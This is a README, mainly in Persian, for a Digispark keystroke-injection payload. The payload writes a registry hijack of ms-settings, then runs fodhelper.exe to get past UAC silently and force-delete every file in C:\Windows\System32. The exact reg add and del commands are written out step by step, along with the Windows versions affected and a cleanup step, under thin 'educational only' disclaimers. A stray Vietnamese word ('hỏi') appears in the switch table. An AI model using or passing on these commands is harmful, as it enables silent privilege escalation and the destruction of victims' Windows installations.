# DeleteSystem32.ino

> ⛔ **DESTRUCTIVE — EDUCATIONAL USE ONLY. TEST ON A VM.**
> Deletes files in `C:\Windows\System32` **without any UAC prompt** via fodhelper bypass.
> Windows will not boot afterwards.

پی‌لود دیجی‌اسپارک که با **بدون هیچ تأیید UAC** فایل‌های `System32` را پاک می‌کند — با تکنیک **fodhelper bypass**.

---

## 🎯 کاری که انجام می‌دهد

از ۴ دستور در Run dialog (`Win+R`) استفاده می‌کند:

### مرحله ۱ — Hijack پروتکل ms-settings
```cmd
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /ve /d "cmd /c del /f /s /q /a C:\Windows\System32\*.*" /f
```
یک کلید در `HKCU` (بدون نیاز به ادمین) می‌سازد که به ویندوز می‌گوید وقتی `ms-settings://` اجرا شد، دستور ما را اجرا کن.

### مرحله ۲ — DelegateExecute خالی
```cmd
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /d "" /f
```
مقدار `DelegateExecute` را خالی می‌کند — شرط لازم برای bypass.

### مرحله ۳ — اجرای fodhelper
```cmd
fodhelper.exe
```
`fodhelper.exe` یک برنامه‌ی **auto-elevate** است (یعنی خودش بدون UAC اجرا می‌شود). چون `ms-settings` را hijack کرده‌ایم، به‌جای Settings، **دستور payload ما را با دسترسی ادمین اجرا می‌کند — بدون هیچ پنجره‌ی UAC**.

### مرحله ۴ — Cleanup (اختیاری)
بعد از ۸ ثانیه کلید `HKCU\Software\Classes\ms-settings` پاک می‌شود.

---

## 🌍 محدودیت زبان

از `DigiKeyboard.print()` استفاده می‌کند → **فقط با کیبورد English (US)** کار می‌کند.
برای همه‌ی زبان‌ها از `DeleteSystem32_AnyLanguage` استفاده کن.

---

## ⚠️ محدودیت‌های bypass

- ممکن است روی **آخرین بیلدهای Windows 11** پچ شده باشد (در آن صورت UAC ظاهر می‌شود)
- روی Windows 10 و اکثر Win11 کار می‌کند
- نیاز به **دسترسی به Run dialog** دارد (یعنی کاربر لاگین کرده باشد)

---

## 🛡️ غیرفعال کردن اجرا

اگر بخواهی فقط تست کنی و اجرا نشود، خط مرحله‌ی ۳ را کامنت کن:

```cpp
// runDlg("fodhelper.exe");   // ⛔ uncomment ONLY to execute payload
```

(دو `reg add` اول فقط کلید registry می‌نویسند — مرحله‌ی ۴ هم آن را پاک می‌کند.)

---

## 📖 توضیح دستور del

```
del /f /s /q /a C:\Windows\System32\*.*
```

| سوئیچ | کار |
|-------|------|
| `/f` | حذف فایل‌های read-only |
| `/s` | حذف در همه‌ی زیرپوشه‌ها |
| `/q` | بدون hỏi |
| `/a` | همه‌ی اتریبیوت‌ها (hidden/system هم) |
| `*.*` | همه‌ی فایل‌ها |

---

## 📚 فایل‌های مرتبط

- `DeleteSystem32_AnyLanguage/` — نسخه‌ی مستقل از زبان کیبورد
- `AdminCmd_AnyLanguage/` — نسخه‌ی غیرمخرب برای cmd ادمین
- `DIGIKEYBOARD_GUIDE.md` — راهنمای کامل DigiKeyboard

---

**فقط برای آموزش — استفاده‌ی غیرمجاز غیرقانونی است**
